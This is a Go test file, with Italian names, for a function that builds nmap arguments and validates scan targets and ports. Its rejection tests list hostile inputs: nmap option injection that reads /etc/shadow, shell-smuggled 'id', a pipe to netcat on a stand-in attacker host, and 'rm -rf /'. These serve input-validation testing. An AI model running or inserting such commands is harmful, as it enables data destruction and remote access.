package main

import (
	"strings"
	"testing"
)

func TestArgomenti(t *testing.T) {
	casi := []struct {
		nome    string
		cfg     config
		attesi  []string
		assenti []string
	}{
		{"base", config{}, []string{"-sT", "-oX", "-", "-T4", "--", "10.0.0.1"}, []string{"-sV", "-p"}},
		{"versioni", config{Versioni: true, IntensitaVersioni: intensita(9)},
			[]string{"-sV", "--version-intensity", "9"}, nil},
		// L'intensita' 0 e' un valore legittimo (scan veloce), non "non
		// impostato": deve arrivare a nmap.
		{"intensita zero", config{Versioni: true, IntensitaVersioni: intensita(0)},
			[]string{"--version-intensity", "0"}, nil},
		{"intensita non detta", config{Versioni: true}, []string{"-sV"}, []string{"--version-intensity"}},
		{"porte", config{Porte: "22, 80,443"}, []string{"-p", "22,80,443"}, []string{"-p-"}},
		{"tutte", config{TutteLePorte: true, Porte: "22"}, []string{"-p-"}, []string{"22"}},
		{"senza ping", config{SenzaPing: true}, []string{"-Pn"}, nil},
		{"os", config{SistemaOperativo: true}, []string{"-O"}, nil},
		{"ritmo", config{Ritmo: 2}, []string{"-T2"}, []string{"-T4"}},
	}
	for _, c := range casi {
		t.Run(c.nome, func(t *testing.T) {
			args, err := Argomenti(c.cfg, "10.0.0.1")
			if err != nil {
				t.Fatalf("Argomenti: %v", err)
			}
			riga := strings.Join(args, " ")
			for _, a := range c.attesi {
				if !contiene(args, a) {
					t.Errorf("manca %q in %q", a, riga)
				}
			}
			for _, a := range c.assenti {
				if contiene(args, a) {
					t.Errorf("non doveva esserci %q in %q", a, riga)
				}
			}
			// Il bersaglio deve sempre stare dopo il separatore.
			if args[len(args)-2] != "--" || args[len(args)-1] != "10.0.0.1" {
				t.Errorf("il bersaglio deve chiudere dopo --, ho %q", riga)
			}
		})
	}
}

// Il bersaglio arriva da fuori — una riga di CSV, l'output di un altro plugin.
// Non deve poter diventare un'opzione di nmap.
func TestArgomentiRifiutaBersagliOstili(t *testing.T) {
	ostili := []string{
		"-oN /etc/passwd",
		"--script=http-shellshock",
		"-iL/etc/shadow",
		"10.0.0.1 --script vuln",
		"10.0.0.1;id",
		"$(id)",
		"`id`",
		"10.0.0.1|nc attaccante 1234",
		"",
		"-",
	}
	for _, h := range ostili {
		if _, err := Argomenti(config{}, h); err == nil {
			t.Errorf("bersaglio %q accettato: doveva essere rifiutato", h)
		}
	}
}

func TestArgomentiBersagliLeciti(t *testing.T) {
	for _, h := range []string{"10.0.0.1", "esempio.it", "srv-01.interno.lan", "10.0.0.0/24", "fe80::1"} {
		if _, err := Argomenti(config{}, h); err != nil {
			t.Errorf("bersaglio %q rifiutato: %v", h, err)
		}
	}
}

func TestArgomentiPorteEValoriFuoriScala(t *testing.T) {
	casi := []config{
		{Porte: "22;rm -rf /"},
		{Porte: "$(id)"},
		{Ritmo: 9},
		{Ritmo: -1},
		{Versioni: true, IntensitaVersioni: intensita(42)},
		{Versioni: true, IntensitaVersioni: intensita(-1)},
	}
	for _, c := range casi {
		if _, err := Argomenti(c, "10.0.0.1"); err == nil {
			t.Errorf("config %+v accettata: doveva essere rifiutata", c)
		}
	}
}
